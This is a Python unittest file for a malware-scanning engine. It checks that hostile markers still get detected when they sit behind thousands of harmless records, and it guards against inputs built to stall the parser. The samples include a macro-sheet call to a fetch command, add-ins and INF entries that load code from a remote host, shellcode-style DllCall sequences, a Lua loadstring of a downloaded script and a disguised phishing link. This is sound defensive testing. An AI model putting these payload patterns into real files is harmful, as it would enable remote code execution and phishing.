# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""Files that put a heap of harmless things in front of the one that counts, or that are made to take long. Everything is made in memory and only
read. Whatever a limit leaves out has to be said in the result."""
import io
import lzma
import struct
import time
import unittest
import zipfile

from tests import _env  # noqa: F401
import addins
import engine as E
import gamecode
import msitable
import netfiles
import oddfiles
import officeways
import winmem
from tests import test_addins as TA, test_chmfile as TC, test_msitable as TM, test_netfiles as TN
from tests._netprog import program
from tests.test_attached_files import SCRIPT, ole

P = lambda s: s.replace('~~', '')
CMD = P(TM.FETCH)


def rate(name, data, path=''):
    r = E.new_result(path or 'C:\\x\\' + name)
    r['name'] = name
    E.analyze_blob(r, name, data, E.new_ctx(), 0, **({'path': path} if path else {}))
    E.finalize(r)
    return r


def rec(kind, body):
    return struct.pack('<HH', kind, len(body)) + body


SHEET = (rec(0x809, b'\0\6\5\0' + b'\0' * 12) + rec(0x85, b'\0\0\0\0\0\1\3\0abc')
         + rec(0x18, struct.pack('<HBBHH', 0x20, 0, 1, 5, 0) + b'\0' * 7 + b'\1' + b'x' * 5))
CALL = rec(6, b'\0' * 20 + b'\x17' + bytes([len(CMD)]) + b'\0' + CMD.encode() + b'\x42\1\x6e\0')


class Decoys(unittest.TestCase):
    def high(self, r, least=45):
        self.assertGreaterEqual(r['score'], least, r['reasons'])

    def test_old_macro_sheets(self):
        front = SHEET + CALL
        cut = front + rec(0, b'\0' * (5112 - len(front))) + b'\x85\0\x20\0'                  # (the last record says more than there is)
        for stream in (front, cut, SHEET + rec(6, b'\0' * 26) * 50_001 + CALL):
            self.high(rate('a.xls', ole({'Workbook': stream})))
        for k in range(len(front)):
            officeways.old_workbook(front[:k])

    def test_parts_of_a_document(self):
        out = io.BytesIO()
        with zipfile.ZipFile(out, 'w') as z:
            z.writestr('[Content_Types].xml', '<Types></Types>')
            z.writestr('word/document.xml', '<w/>')
            for k in range(20_001):
                z.writestr(f'a/{k}', b'')
            z.writestr('docProps/custom.xml', '<Properties><property name="_AssemblyLocation"><vt:lpwstr>http://45.83.12.9/a.vsto|x</vt:lpwstr></property></Properties>')
        self.high(rate('a.docx', out.getvalue()))

    def test_what_a_program_keeps(self):
        run = (10, 'RUNPROGRAM', CMD.encode() + b'\0')
        for kind in (3, 10):
            self.high(rate('a.exe', TA.program([(kind, f'A{k}', b'1234') for k in range(2100)] + [run])))
        own = (10, '>AUTOHOTKEY SCRIPT<', f'; <COMPILER: v1.1>\nRun, {CMD}\n'.encode())
        r = rate('a.exe', TA.program([(10, f'0{k}', b'; <COMPILER: v1>\nx := %d\n' % k) for k in range(40)] + [own]))
        self.high(r)
        self.assertTrue(r['incomplete'])
        fine = rate('a.exe', TA.program([(3, f'A{k}', b'1234') for k in range(2100)] + [(10, 'DATA', b'hello')]))
        self.assertLess(fine['score'], 20)
        self.assertFalse(fine.get('incomplete'))

    def test_packed_in_an_add_in(self):
        how = [{'id': lzma.FILTER_LZMA1, 'dict_size': 1 << 20}]
        pack = lambda b: lzma.compress(b, lzma.FORMAT_ALONE, filters=how)
        r = rate('a.xll', TA.program([('ASSEMBLY_LZMA', 'A', pack(bytes(addins.ROOM))), ('ASSEMBLY_LZMA', 'B', pack(b'MZ' + bytes(200)))]))
        self.assertTrue(r['incomplete'])

    def test_the_start_file_of_discord(self):
        for data in (b'/*' + b'x' * 210_000 + b'*/other();', b' ' * 210_000 + b'other();'):
            self.assertTrue(addins.start_of_discord(TA.CORE, data))

    def test_help_files(self):
        bad, fine = (TC.RUNS % P(TC.FETCH)).encode(), P(TC.TEXT).encode()
        heap = {f'/a{k:02}.cmd': b'echo %d\r\n' % k for k in range(45)}
        self.high(rate('m.chm', TC.book({**heap, '/z.cmd': SCRIPT if isinstance(SCRIPT, bytes) else SCRIPT.encode()})))
        self.assertFalse(rate('m.chm', TC.book(heap)).get('incomplete'))
        for one, other in ((bad, fine), (fine, bad)):                                     # two pages of the same name
            self.high(rate('m.chm', TC.book({'/a.htm': one, '/b.htm': other}).replace(b'\x06/b.htm', b'\x06/a.htm')))
        self.high(rate('m.chm', TC.book({'/a.htm': bad.replace(b'<PARAM name="Button"', b'<!--' + b'x' * 9000 + b'--><PARAM name="Button"')})))

    def test_installers(self):
        act = (34, 'SystemFolder', CMD)
        js = TM.filled(TM.HIGH['script'])['actions'][0]
        for actions in ([(34, 'SystemFolder', 'x y')] * 20_001 + [act], [(38, '', f'x = {k}') for k in range(50)] + [js]):
            self.assertGreaterEqual(TM.rate(actions=actions)[0], 45)
        lost = TM.package([act]).replace(msitable.packed('_StringData').encode('utf-16-le'), msitable.packed('_StringDat').encode('utf-16-le') + b'x\0')
        r = rate('a.msi', lost)
        self.assertTrue(r['incomplete'])
        self.assertLess(r['score'], 20)
        self.assertIsNone(msitable.lines(ole({'Workbook': b'x'})))                         # no such package: nothing to say

    def test_one_bad_row_does_not_hide_the_other_files(self):
        data = bytearray(program({'Main': []}, files=[('tool.ps1', P(TN.BAD).encode()), ('b', b'hello' * 30)]))
        t = netfiles.netcode.Tables(data)
        struct.pack_into('<I', data, t.start[0x28] + t.form[0x28].size, 0x7FFFFFF0)
        head = t.at(struct.unpack_from('<I', data, struct.unpack_from('<I', data, 60)[0] + 24 + 96 + 14 * 8)[0])
        struct.pack_into('<I', data, head + 28, 0xFFFFFFFF)
        self.assertEqual([x[0] for x in netfiles.read(bytes(data))[0]], ['tool.ps1'])

    def test_rarer_kinds(self):
        far, near = '<url>\\\\45.83.12.9@80\\x\\</url>', ''.join(f'<url>\\\\nas{k}\\share\\</url>' for k in range(250))
        for front in (near, '<!--' + 'x' * 2_100_000 + '-->'):
            self.assertEqual([x[0] for x in oddfiles.signs('library-ms', front + far)], [45])
        self.assertEqual(oddfiles.signs('library-ms', near), [])
        task = '<Task xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task"><LogonTrigger/>%s</Task>'
        fine = '<Command>C:\\Program Files\\a%d.exe</Command>'
        more = ''.join(fine % k for k in range(60))
        self.assertEqual([x[0] for x in oddfiles.signs('xml', (task % (more + '<Command>C:\\Users\\Public\\a.exe</Command>')).lower())], [30])
        self.assertEqual(oddfiles.signs('xml', (task % more).lower()), [])
        self.assertTrue(rate('a.library-ms', b'<libraryDescription>' + b' ' * (4 << 20))['incomplete'])
        setup = P('[x]\r\nRegisterOCXs=y\r\n[y]\r\nscr~~obj.dll,NI,https://a.example.invalid/x\r\n').encode()
        large = b'[Version]\r\n' + b'; a driver\r\n' * 400_000
        self.assertGreaterEqual(rate('a.inf', large + setup)['score'], 45)
        self.assertFalse(rate('a.inf', large).get('incomplete'))

    def test_calls_for_memory(self):
        one, two = P('DllCall("Virtual~~Alloc")\n'), P('DllCall("RtlMove~~Memory")\nDllCall("Create~~Thread")\n')
        self.assertEqual([x[0] for x in winmem.signs('ahk', one * 500 + two)], [45])
        self.assertEqual(winmem.signs('ahk', one * 500), [])

    def test_scripts_for_games(self):
        get = 'PerformHttp' + 'Request("https://a.example.invalid/x", function(a, b, c) '
        run = get + P('assert(lo~~ad(b))() end)\n')
        fine = (get + 'print(a) end)\n' + 'x = 1\n' * 160) * 300
        self.assertEqual([x[0] for x in gamecode.signs(fine + run)], [45])
        self.assertEqual(gamecode.signs(fine), [])
        for remark in ('--[[ %s ]]', '--[==[ %s ]] ]==]', '-- %s\n'):
            self.assertEqual(gamecode.signs(remark % run.strip()), [], remark)
            self.assertEqual([x[0] for x in gamecode.signs(remark % 'x' + run)], [45], remark)
        self.assertEqual([x[0] for x in gamecode.signs('--[[ never closed\n' + run)], [45])


class Said(unittest.TestCase):
    def test_a_lying_link_behind_many_others(self):
        import mailtext
        heap = ''.join(f'<a href="https://a.example.invalid/{k}">read {k}</a>\n' for k in range(5000))
        lie = '<a href="http://45.83.12.9/x">https://www.example.com/account</a>'
        self.assertTrue(mailtext.links(heap + lie))
        self.assertEqual(mailtext.links(heap), [])

    def test_macros_behind_a_heap_of_remarks(self):
        data = b"' nothing\r\n" * 400_000 + b'Sub a()\r\nEnd Sub\r\n'
        self.assertFalse(rate('a.bas', b'Sub a()\r\nEnd Sub\r\n').get('incomplete'))
        self.assertFalse(rate('a.bas', b'Sub b()\r\nEnd Sub\r\n' + data).get('incomplete'))          # (remarks are left out, the rest is read)
        code = b'Sub b()\r\n' + b'x = x + 1\r\n' * 600_000 + b'End Sub\r\n'
        self.assertTrue(rate('a.bas', code).get('incomplete'))


class Time(unittest.TestCase):
    def test_made_to_take_long(self):
        start = time.perf_counter()
        gamecode.signs('http.x\n' + '--[[x\n' * 20_000)
        gamecode.signs('http.x\n' + ''.join('--[' + '=' * (k % 300) + '[x\n' for k in range(8000)))
        oddfiles.signs('gradle', '"' + '\\"' * 100_000)
        oddfiles.signs('gradle', ('commandline ' + '\\"' * 3900 + '\n') * 100)
        self.assertLess(time.perf_counter() - start, 5)


if __name__ == '__main__':
    unittest.main()
